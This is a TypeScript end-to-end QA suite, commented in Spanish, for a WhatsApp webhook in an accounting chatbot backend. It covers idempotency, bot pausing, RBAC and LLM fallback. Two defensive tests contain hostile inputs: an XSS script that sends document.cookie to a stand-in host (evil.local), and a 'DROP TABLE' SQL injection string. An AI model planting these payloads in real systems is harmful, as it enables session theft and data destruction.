/**
 * QA PROFUNDO — E2E REAL DEL WEBHOOK DE WHATSAPP
 *
 * A diferencia de la suite de 80 casos (que llama a BotOrchestrator directamente),
 * aquí se envía el payload real de Evolution API a POST /api/whatsapp/webhook y se
 * verifican EFECTOS: filas en BD, cola, botPaused, mensajes guardados y número de
 * llamadas al LLM. Evolution, Bunny y DeepSeek están mockeados.
 *
 * Requisitos:
 *   - backend/.env.test apuntando a una BD local (ver src/scripts/qa/env.ts)
 *   - esquema aplicado: npx prisma db push (contra la BD de .env.test)
 *
 * Ejecutar:
 *   npx tsx src/scripts/qa/webhook.e2e.ts
 */
import './env';

import assert from 'node:assert/strict';
import request from 'supertest';
import jwt from 'jsonwebtoken';
import { app } from '../../index';
import { prisma } from '../../lib/prisma';
import { EvolutionApiService } from '../../services/EvolutionApiService';
import { BunnyStorageService } from '../../services/BunnyStorageService';
import { DebounceQueueSkill } from '../../services/bot/skills/debounceQueueSkill';

// ============================================================
// Infra de pruebas
// ============================================================
interface TestResult {
  id: string;
  name: string;
  passed: boolean;
  finding?: boolean;
  detail?: string;
}

const results: TestResult[] = [];

async function run(id: string, name: string, fn: () => Promise<void>, opts?: { finding?: boolean }) {
  try {
    await fn();
    results.push({ id, name, passed: true });
    console.log(`✅ ${id} — ${name}`);
  } catch (error: any) {
    results.push({ id, name, passed: false, finding: opts?.finding, detail: error?.message || String(error) });
    console.error(`❌ ${id} — ${name}\n   → ${error?.message || error}`);
  }
}

// ============================================================
// Mocks de salidas externas
// ============================================================
const sentTexts: Array<{ number: string; text: string }> = [];
const sentMedia: Array<{ number: string; mediaUrl?: string; fileName?: string }> = [];
const llmCalls: any[] = [];

const originals = {
  sendText: EvolutionApiService.sendTextMessage,
  sendMediaUrl: EvolutionApiService.sendMediaUrl,
  sendMediaMessage: EvolutionApiService.sendMediaMessage,
  uploadWhatsappMedia: BunnyStorageService.uploadWhatsappMedia,
  uploadFile: BunnyStorageService.uploadFile,
  fetch: globalThis.fetch,
};

function installMocks() {
  EvolutionApiService.sendTextMessage = async (opts: any) => {
    sentTexts.push({ number: opts.number, text: opts.text });
    return { success: true, data: { key: { id: `MOCK_TXT_${Date.now()}_${Math.random()}` } } } as any;
  };
  EvolutionApiService.sendMediaUrl = async (opts: any) => {
    sentMedia.push(opts);
    return { success: true, data: { key: { id: `MOCK_MEDIA_${Date.now()}_${Math.random()}` } } } as any;
  };
  EvolutionApiService.sendMediaMessage = async (opts: any) => {
    sentMedia.push(opts);
    return { success: true, data: { key: { id: `MOCK_MEDIA_${Date.now()}_${Math.random()}` } } } as any;
  };
  BunnyStorageService.uploadWhatsappMedia = async (opts: any) => ({
    bunnyUrl: `https://qa.local/whatsapp-media/${opts.phone}/${opts.fileName}`,
    bunnyPath: `whatsapp-media/${opts.phone}/${opts.fileName}`,
  });
  BunnyStorageService.uploadFile = async (opts: any) => ({
    bunnyPath: `qa/${opts.fileName}`,
    bunnyUrl: `https://qa.local/qa/${opts.fileName}`,
    fileType: 'pdf',
    isLocalFallback: false,
  });

  // LLM simulado: respuesta de texto plana, sin tool_calls.
  (globalThis as any).fetch = async (input: any, init?: any) => {
    const url = String(input);
    if (url.includes('api.deepseek.com')) {
      let body: any = {};
      try {
        body = JSON.parse(init?.body || '{}');
      } catch {
        body = {};
      }
      llmCalls.push(body);
      return {
        ok: true,
        json: async () => ({
          choices: [{ message: { content: 'Con gusto, quedamos atentos a tu solicitud.' } }],
        }),
      } as any;
    }
    throw new Error(`Llamada fetch no mockeada en QA: ${url}`);
  };
}

function restoreMocks() {
  EvolutionApiService.sendTextMessage = originals.sendText;
  EvolutionApiService.sendMediaUrl = originals.sendMediaUrl;
  EvolutionApiService.sendMediaMessage = originals.sendMediaMessage;
  BunnyStorageService.uploadWhatsappMedia = originals.uploadWhatsappMedia;
  BunnyStorageService.uploadFile = originals.uploadFile;
  (globalThis as any).fetch = originals.fetch;
}

// ============================================================
// Helpers
// ============================================================
function payload(opts: {
  phone: string;
  text?: string;
  messageId: string;
  fromMe?: boolean;
  pushName?: string;
  message?: any;
}) {
  return {
    event: 'messages.upsert',
    instance: 'qa-instance',
    data: {
      key: {
        remoteJid: `${opts.phone}@s.whatsapp.net`,
        fromMe: Boolean(opts.fromMe),
        id: opts.messageId,
      },
      pushName: opts.pushName || 'Cliente QA',
      message: opts.message || { conversation: opts.text || '' },
    },
  };
}

function webhook(body: any) {
  return request(app).post('/api/whatsapp/webhook').send(body);
}

async function waitFor(check: () => Promise<boolean>, timeoutMs = 6000, label = 'condición') {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (await check()) return;
    await new Promise((r) => setTimeout(r, 60));
  }
  throw new Error(`Timeout esperando ${label} (${timeoutMs}ms)`);
}

async function countTickets(phone: string) {
  return prisma.chatTicket.count({ where: { whatsappPhone: phone } });
}

async function ticketFor(phone: string) {
  return prisma.chatTicket.findFirst({ where: { whatsappPhone: phone }, orderBy: { updatedAt: 'desc' } });
}

async function countMessages(ticketId: number, senderType?: string) {
  return prisma.chatMessage.count({
    where: { ticketId, ...(senderType ? { senderType } : {}) },
  });
}

function tokenFor(user: { id: number; username: string; role: 'ADMIN_MAYRA' | 'ASISTENTE'; fullName: string }) {
  return jwt.sign(
    { id: user.id, username: user.username, role: user.role, fullName: user.fullName },
    process.env.JWT_SECRET as string,
    { expiresIn: '1h' }
  );
}

// ============================================================
// Fixtures
// ============================================================
const PH = {
  dup: '593990010001',
  echo: '593990010002',
  human: '593990010003',
  paused: '593990010004',
  closed: '593990010005',
  prospect: '593990010006',
  xss: '593990010007',
  sqli: '593990010008',
  long: '593990010009',
  secret: '593990010010',
  llmFail: '593990010011',
  internal: '593990010901',
  rbac: '593990010201',
};

const MSG_PREFIX = 'QAWEB_';
const EXTRA_PHONES = ['593990010202', '593990010203', '593990010301', '593990010302'];
const phones = [...Object.values(PH), ...EXTRA_PHONES];

let admin: any;
let assistant: any;
let internalUser: any;
let rbacTickets: Record<string, number> = {};

async function cleanup() {
  await prisma.processedWebhookEvent.deleteMany({ where: { messageId: { startsWith: MSG_PREFIX } } });

  const tickets = await prisma.chatTicket.findMany({
    where: { whatsappPhone: { in: phones } },
    select: { id: true },
  });
  const ids = tickets.map((t) => t.id);
  if (ids.length) {
    await prisma.chatMessage.deleteMany({ where: { ticketId: { in: ids } } });
    await prisma.chatTicket.deleteMany({ where: { id: { in: ids } } });
  }

  await prisma.botSession.deleteMany({ where: { whatsappPhone: { in: phones } } });
  await prisma.outboundQueueJob.deleteMany({ where: { whatsappPhone: { in: phones } } });
  await prisma.paymentPromise.deleteMany({ where: { clientOwner: { whatsappPhone: { in: phones } } } });

  const clients = await prisma.clientOwner.findMany({
    where: { whatsappPhone: { in: phones } },
    select: { id: true },
  });
  const clientIds = clients.map((c) => c.id);
  if (clientIds.length) {
    await prisma.ledgerEntry.deleteMany({ where: { clientOwnerId: { in: clientIds } } });
    await prisma.document.deleteMany({ where: { taxpayer: { clientOwnerId: { in: clientIds } } } });
    await prisma.taxpayer.deleteMany({ where: { clientOwnerId: { in: clientIds } } });
    await prisma.clientOwner.deleteMany({ where: { id: { in: clientIds } } });
  }

  await prisma.user.deleteMany({
    where: { username: { in: ['qa_web_admin', 'qa_web_asistente', 'qa_web_interno'] } },
  });
}

async function setup() {
  await cleanup();

  admin = await prisma.user.create({
    data: {
      username: 'qa_web_admin',
      passwordHash: 'dummy',
      fullName: 'Mayra QA Web',
      role: 'ADMIN_MAYRA',
    },
  });

  assistant = await prisma.user.create({
    data: {
      username: 'qa_web_asistente',
      passwordHash: 'dummy',
      fullName: 'Asistente QA Web',
      role: 'ASISTENTE',
    },
  });

  internalUser = await prisma.user.create({
    data: {
      username: 'qa_web_interno',
      passwordHash: 'dummy',
      fullName: 'Interno QA Web',
      phone: PH.internal,
      role: 'ASISTENTE',
    },
  });

  // Cliente registrado para el flujo de duplicados
  await prisma.clientOwner.create({
    data: {
      fullName: 'Cliente QA Duplicados',
      whatsappPhone: PH.dup,
      securityPin: '4829',
    },
  });

  // Tickets de RBAC: una por cola
  for (const [queue, phone] of [
    ['OPERATIVA_CHICAS', PH.rbac],
    ['GERENCIAL_MAYRA', '593990010202'],
    ['COBRANZA', '593990010203'],
  ] as const) {
    const t = await prisma.chatTicket.create({
      data: {
        whatsappPhone: phone,
        queueType: queue,
        subject: `QA WEB ${queue}`,
        status: 'ABIERTO',
      },
    });
    rbacTickets[queue] = t.id;
  }

  console.log('🌱 Fixtures QA Web listos.\n');
}

// ============================================================
// Suite
// ============================================================
async function suite() {
  // ---------- Salud ----------
  await run('WEB-00', 'La app Express responde /health sin levantar puerto', async () => {
    const res = await request(app).get('/health');
    assert.equal(res.status, 200);
    assert.equal(res.body.status, 'ok');
  });

  // ---------- Filtros de entrada (0 efectos) ----------
  await run('WEB-01', 'Grupo @g.us: 200 IGNORED y 0 tickets / 0 mensajes / 0 LLM', async () => {
    const beforeTickets = await countTickets(PH.prospect);
    const beforeLlm = llmCalls.length;
    const res = await webhook({
      ...payload({ phone: '120363049582', text: 'Hola', messageId: `${MSG_PREFIX}GROUP_1` }),
      data: { key: { remoteJid: '120363049582@g.us', fromMe: false, id: `${MSG_PREFIX}GROUP_1` }, message: { conversation: 'Hola' } },
    });
    assert.equal(res.status, 200);
    assert.equal(res.body.status, 'IGNORED_GROUP_OR_BROADCAST');
    assert.equal(await countTickets(PH.prospect), beforeTickets);
    assert.equal(llmCalls.length, beforeLlm);
    assert.equal(sentTexts.length, 0);
  });

  await run('WEB-02', 'status@broadcast: ignorado sin crear ticket', async () => {
    const res = await webhook({
      ...payload({ phone: 'status', text: 'estado', messageId: `${MSG_PREFIX}STATUS_1` }),
      data: { key: { remoteJid: 'status@broadcast', fromMe: false, id: `${MSG_PREFIX}STATUS_1` }, message: { conversation: 'estado' } },
    });
    assert.equal(res.body.status, 'IGNORED_GROUP_OR_BROADCAST');
    assert.equal(await countTickets('status'), 0);
  });

  await run('WEB-03', '@broadcast genérico: ignorado', async () => {
    const res = await webhook({
      ...payload({ phone: 'x', text: 'difusion', messageId: `${MSG_PREFIX}BC_1` }),
      data: { key: { remoteJid: '12345@broadcast', fromMe: false, id: `${MSG_PREFIX}BC_1` }, message: { conversation: 'difusion' } },
    });
    assert.equal(res.body.status, 'IGNORED_GROUP_OR_BROADCAST');
  });

  await run('WEB-04', 'remoteJid vacío: ignorado sin excepción', async () => {
    const res = await webhook({
      ...payload({ phone: '', text: 'sin jid', messageId: `${MSG_PREFIX}NOJID_1` }),
      data: { key: { remoteJid: '', fromMe: false, id: `${MSG_PREFIX}NOJID_1` }, message: { conversation: 'sin jid' } },
    });
    assert.equal(res.body.status, 'IGNORED_GROUP_OR_BROADCAST');
  });

  // ---------- Idempotencia ----------
  await run('WEB-05', 'Mismo key.id 3 veces: 1 solo procesamiento y 1 sola llamada al LLM', async () => {
    const id = `${MSG_PREFIX}DUP_1`;
    const body = payload({ phone: PH.dup, text: 'Necesito revisar mi saldo pendiente', messageId: id });

    const r1 = await webhook(body);
    const r2 = await webhook(body);
    const r3 = await webhook(body);

    assert.equal(r1.body.status, 'SUCCESS');
    assert.equal(r2.body.status, 'ALREADY_PROCESSED');
    assert.equal(r3.body.status, 'ALREADY_PROCESSED');

    await waitFor(async () => (await countTickets(PH.dup)) === 1, 8000, 'ticket de duplicados');
    const ticket = await ticketFor(PH.dup);
    await waitFor(async () => (await countMessages(ticket!.id, 'CLIENT')) >= 1, 8000, 'mensaje cliente');

    assert.equal(await countTickets(PH.dup), 1, 'Debe existir 1 solo ticket');
    assert.equal(await countMessages(ticket!.id, 'CLIENT'), 1, 'Debe existir 1 solo mensaje CLIENT');
    assert.equal(llmCalls.length, 1, 'El LLM debe ejecutarse 1 sola vez');
    assert.equal(
      await prisma.processedWebhookEvent.count({ where: { messageId: id } }),
      1,
      'Debe existir 1 solo registro de idempotencia'
    );
  });

  // ---------- Anti-eco / intervención humana ----------
  await run('WEB-06', 'Eco del propio bot (fromMe + id ya procesado): no pausa el bot', async () => {
    const t = await prisma.chatTicket.create({
      data: { whatsappPhone: PH.echo, queueType: 'OPERATIVA_CHICAS', subject: 'QA WEB eco', status: 'ABIERTO' },
    });
    const id = `${MSG_PREFIX}ECHO_1`;
    await prisma.processedWebhookEvent.create({ data: { messageId: id } });

    const res = await webhook(payload({ phone: PH.echo, text: 'Mensaje del bot', messageId: id, fromMe: true }));
    assert.equal(res.body.status, 'ALREADY_PROCESSED');

    const after = await prisma.chatTicket.findUnique({ where: { id: t.id } });
    assert.equal(after?.botPaused, false, 'El eco del bot no debe pausar el ticket');
    assert.equal(await countMessages(t.id, 'HUMAN'), 0);
  });

  await run('WEB-07', 'Mayra escribe desde su celular (fromMe, id nuevo): guarda HUMAN y pausa', async () => {
    const t = await prisma.chatTicket.create({
      data: { whatsappPhone: PH.human, queueType: 'OPERATIVA_CHICAS', subject: 'QA WEB humano', status: 'ABIERTO' },
    });

    const res = await webhook(
      payload({ phone: PH.human, text: 'Hola, te atiendo yo personalmente', messageId: `${MSG_PREFIX}HUMAN_1`, fromMe: true })
    );
    assert.equal(res.body.status, 'HUMAN_INTERVENTION_RECORDED');

    const after = await prisma.chatTicket.findUnique({ where: { id: t.id } });
    assert.equal(after?.botPaused, true, 'La intervención humana debe pausar el bot');
    assert.equal(await countMessages(t.id, 'HUMAN'), 1);
  });

  // ---------- botPaused ----------
  await run('WEB-08', 'Ticket pausado: guarda mensaje, marca atención y NO llama al LLM', async () => {
    const t = await prisma.chatTicket.create({
      data: { whatsappPhone: PH.paused, queueType: 'OPERATIVA_CHICAS', subject: 'QA WEB pausado', status: 'ABIERTO', botPaused: true },
    });
    const beforeLlm = llmCalls.length;
    const beforeSent = sentTexts.length;

    const res = await webhook(
      payload({ phone: PH.paused, text: 'Hola, sigo esperando respuesta', messageId: `${MSG_PREFIX}PAUSED_1` })
    );
    assert.equal(res.body.status, 'BOT_PAUSED_HUMAN_IN_CONTROL');

    const after = await prisma.chatTicket.findUnique({ where: { id: t.id } });
    assert.equal(after?.needsHumanAttention, true);
    assert.equal(await countMessages(t.id, 'CLIENT'), 1);
    assert.equal(llmCalls.length, beforeLlm, 'No debe llamarse al LLM con el bot pausado');
    assert.equal(sentTexts.length, beforeSent, 'No debe enviarse nada con el bot pausado');
  });

  await run('WEB-09', 'Ticket CERRADO no silencia: el siguiente mensaje abre ticket nuevo', async () => {
    await prisma.chatTicket.create({
      data: { whatsappPhone: PH.closed, queueType: 'OPERATIVA_CHICAS', subject: 'QA WEB cerrado', status: 'CERRADO', botPaused: false },
    });

    const res = await webhook(
      payload({ phone: PH.closed, text: 'Necesito una nueva consulta contable', messageId: `${MSG_PREFIX}CLOSED_1` })
    );
    assert.equal(res.body.status, 'SUCCESS');

    await waitFor(async () => (await countTickets(PH.closed)) === 2, 8000, 'ticket nuevo tras cierre');
    const latest = await ticketFor(PH.closed);
    assert.equal(latest?.status, 'ABIERTO');
  });

  // ---------- Prospecto ----------
  await run('WEB-10', 'Número desconocido: crea ticket pero NO contamina ClientOwner', async () => {
    const res = await webhook(
      payload({ phone: PH.prospect, text: 'Buenas, busco contadora para mi negocio', messageId: `${MSG_PREFIX}PROSPECT_1` })
    );
    assert.equal(res.body.status, 'SUCCESS');

    await waitFor(async () => (await countTickets(PH.prospect)) === 1, 8000, 'ticket de prospecto');
    const owner = await prisma.clientOwner.findFirst({ where: { whatsappPhone: PH.prospect } });
    assert.equal(owner, null, 'Un prospecto no debe insertarse en ClientOwner');
  });

  // ---------- Entradas hostiles ----------
  await run('WEB-11', 'XSS almacenado como texto plano (no se ejecuta, no rompe)', async () => {
    const xss = `<script>fetch('https://evil.local?c='+document.cookie)</script> Hola`;
    const res = await webhook(payload({ phone: PH.xss, text: xss, messageId: `${MSG_PREFIX}XSS_1` }));
    assert.equal(res.status, 200);

    await waitFor(async () => (await countTickets(PH.xss)) === 1, 8000, 'ticket XSS');
    const ticket = await ticketFor(PH.xss);
    await waitFor(async () => (await countMessages(ticket!.id, 'CLIENT')) === 1, 8000, 'mensaje XSS');
    const msg = await prisma.chatMessage.findFirst({ where: { ticketId: ticket!.id, senderType: 'CLIENT' } });
    assert.equal(msg?.content, xss, 'El texto debe conservarse íntegro como dato');
  });

  await run('WEB-12', "SQLi: la tabla Taxpayer sigue intacta y no hay 500", async () => {
    const before = await prisma.taxpayer.count();
    const res = await webhook(
      payload({ phone: PH.sqli, text: "'; DROP TABLE Taxpayer; -- necesito información", messageId: `${MSG_PREFIX}SQLI_1` })
    );
    assert.equal(res.status, 200);
    assert.equal(await prisma.taxpayer.count(), before, 'La tabla Taxpayer no debe alterarse');
  });

  await run('WEB-13', 'Payload de 4.500 caracteres: 200 y mensaje guardado sin crash', async () => {
    const longText = 'Ley tributaria '.repeat(300).slice(0, 4500);
    const res = await webhook(payload({ phone: PH.long, text: longText, messageId: `${MSG_PREFIX}LONG_1` }));
    assert.equal(res.status, 200);

    await waitFor(async () => (await countTickets(PH.long)) === 1, 8000, 'ticket payload largo');
    const ticket = await ticketFor(PH.long);
    await waitFor(async () => (await countMessages(ticket!.id, 'CLIENT')) === 1, 8000, 'mensaje largo');
    const msg = await prisma.chatMessage.findFirst({ where: { ticketId: ticket!.id, senderType: 'CLIENT' } });
    assert.equal(msg?.content, longText.trim(), 'El payload debe guardarse (trim de espacios finales)');
  });

  // ---------- Secreto de webhook ----------
  await run('WEB-14', 'WHATSAPP_WEBHOOK_SECRET: secreto incorrecto 401, correcto procesa', async () => {
    process.env.WHATSAPP_WEBHOOK_SECRET = 'qa-secret';
    try {
      const bad = await request(app)
        .post('/api/whatsapp/webhook')
        .set('x-webhook-secret', 'incorrecto')
        .send(payload({ phone: PH.secret, text: 'Hola', messageId: `${MSG_PREFIX}SECRET_BAD` }));
      assert.equal(bad.status, 401);

      const good = await request(app)
        .post('/api/whatsapp/webhook')
        .set('x-webhook-secret', 'qa-secret')
        .send(payload({ phone: PH.secret, text: 'Necesito una declaración', messageId: `${MSG_PREFIX}SECRET_OK` }));
      assert.equal(good.status, 200);
      assert.equal(good.body.status, 'SUCCESS');
    } finally {
      delete process.env.WHATSAPP_WEBHOOK_SECRET;
    }
  });

  // ---------- Usuario interno ----------
  await run('WEB-15', 'Teléfono de usuario interno ASISTENTE: se ignora, no entra al bot', async () => {
    const res = await webhook(
      payload({ phone: PH.internal, text: 'Hola, prueba interna', messageId: `${MSG_PREFIX}INTERNAL_1` })
    );
    assert.equal(res.body.status, 'IGNORED_INTERNAL_USER');
    assert.equal(await countTickets(PH.internal), 0);
  });

  // ---------- RBAC (según docs/06 y DESIGN.md) ----------
  const assistantToken = tokenFor(assistant);
  const adminToken = tokenFor(admin);

  await run(
    'WEB-16',
    'RBAC /chats: ASISTENTE solo debe ver OPERATIVA_CHICAS',
    async () => {
      const res = await request(app)
        .get('/api/whatsapp/chats')
        .set('Authorization', `Bearer ${assistantToken}`);
      assert.equal(res.status, 200);
      const queues = new Set((res.body.data || []).map((t: any) => t.queueType));
      assert.deepEqual([...queues], ['OPERATIVA_CHICAS'], `Colas visibles: ${[...queues].join(', ')}`);
    },
    { finding: true }
  );

  await run(
    'WEB-17',
    'RBAC /messages: ASISTENTE no debe leer ticket de GERENCIAL_MAYRA',
    async () => {
      const res = await request(app)
        .get(`/api/whatsapp/messages/${rbacTickets['GERENCIAL_MAYRA']}`)
        .set('Authorization', `Bearer ${assistantToken}`);
      assert.ok(res.status === 403 || res.status === 404, `Esperado 403/404, recibido ${res.status}`);
    },
    { finding: true }
  );

  await run(
    'WEB-18',
    'RBAC /send-reply: ASISTENTE no debe responder ticket de GERENCIAL_MAYRA',
    async () => {
      const res = await request(app)
        .post('/api/whatsapp/send-reply')
        .set('Authorization', `Bearer ${assistantToken}`)
        .send({ phone: '593990010202', message: 'Respuesta no autorizada', ticketId: rbacTickets['GERENCIAL_MAYRA'] });
      assert.ok(res.status === 403 || res.status === 404, `Esperado 403/404, recibido ${res.status}`);
    },
    { finding: true }
  );

  // ---------- Operación humana permitida ----------
  await run('WEB-19', 'ADMIN responde un ticket: guarda HUMAN y pausa el bot', async () => {
    const t = await prisma.chatTicket.create({
      data: { whatsappPhone: '593990010301', queueType: 'OPERATIVA_CHICAS', subject: 'QA WEB reply', status: 'ABIERTO' },
    });
    const res = await request(app)
      .post('/api/whatsapp/send-reply')
      .set('Authorization', `Bearer ${adminToken}`)
      .send({ phone: '593990010301', message: 'Hola, te ayudo con eso', ticketId: t.id });

    assert.equal(res.status, 200);
    const after = await prisma.chatTicket.findUnique({ where: { id: t.id } });
    assert.equal(after?.botPaused, true);
    const msg = await prisma.chatMessage.findFirst({ where: { ticketId: t.id, senderType: 'HUMAN' } });
    assert.equal(msg?.content, 'Hola, te ayudo con eso');
  });

  await run('WEB-20', 'Cerrar ticket reactiva botPaused=false', async () => {
    const t = await prisma.chatTicket.create({
      data: { whatsappPhone: '593990010302', queueType: 'OPERATIVA_CHICAS', subject: 'QA WEB toggle', status: 'ABIERTO', botPaused: true },
    });
    const res = await request(app)
      .patch(`/api/whatsapp/tickets/${t.id}/toggle-bot`)
      .set('Authorization', `Bearer ${adminToken}`)
      .send({ closeTicket: true });

    assert.equal(res.status, 200);
    const after = await prisma.chatTicket.findUnique({ where: { id: t.id } });
    assert.equal(after?.status, 'CERRADO');
    assert.equal(after?.botPaused, false);
  });

  // ---------- Resiliencia: LLM caído ----------
  await run(
    'WEB-21',
    'Si DeepSeek falla, el mensaje del cliente se guarda y hay respuesta de fallback',
    async () => {
      const originalFetch = (globalThis as any).fetch;
      (globalThis as any).fetch = async () => {
        throw new Error('LLM caído simulado en QA');
      };
      try {
        const res = await webhook(
          payload({ phone: PH.llmFail, text: 'Necesito ayuda con mi declaración de renta', messageId: `${MSG_PREFIX}LLMFAIL_1` })
        );
        assert.equal(res.status, 200);

        await waitFor(async () => (await countTickets(PH.llmFail)) === 1, 8000, 'ticket con LLM caído');
        const ticket = await ticketFor(PH.llmFail);
        await waitFor(async () => (await countMessages(ticket!.id, 'CLIENT')) === 1, 4000, 'mensaje cliente con LLM caído');
        const hasFallback =
          (await countMessages(ticket!.id, 'BOT')) >= 1 || sentTexts.some((s) => s.number === PH.llmFail);
        assert.ok(hasFallback, 'Debe existir una respuesta de fallback al cliente');
      } finally {
        (globalThis as any).fetch = originalFetch;
      }
    },
    { finding: true }
  );
}

// ============================================================
// Main
// ============================================================
async function main() {
  console.log('🔬 QA PROFUNDO — E2E del webhook (Evolution mockeado, BD local)\n');
  if (process.env.DATABASE_URL) {
    console.log(`🗄️  BD: ${process.env.DATABASE_URL.split('@').pop()}`);
  }

  installMocks();
  try {
    await setup();
    await suite();
  } finally {
    DebounceQueueSkill.clearAll();
    await cleanup();
    restoreMocks();
    await prisma.$disconnect();
  }

  const total = results.length;
  const passed = results.filter((r) => r.passed).length;
  const failed = results.filter((r) => !r.passed);
  const findings = failed.filter((r) => r.finding);

  console.log('\n===============================================================');
  console.log('RESUMEN E2E WEBHOOK');
  console.log('===============================================================');
  console.log(`Total: ${total} | PASS: ${passed} | FAIL: ${failed.length}`);
  if (findings.length) {
    console.log(`\n⚠️  Hallazgos de política/RBAC (revisar con Mayra): ${findings.length}`);
    for (const f of findings) console.log(`   - ${f.id}: ${f.name}`);
  }
  const realFailures = failed.filter((r) => !r.finding);
  if (realFailures.length) {
    console.log(`\n❌ Fallos reales: ${realFailures.length}`);
    for (const f of realFailures) console.log(`   - ${f.id}: ${f.detail}`);
  }

  process.exit(failed.length === 0 ? 0 : 1);
}

main().catch((err) => {
  console.error('Error crítico en E2E:', err);
  process.exit(1);
});
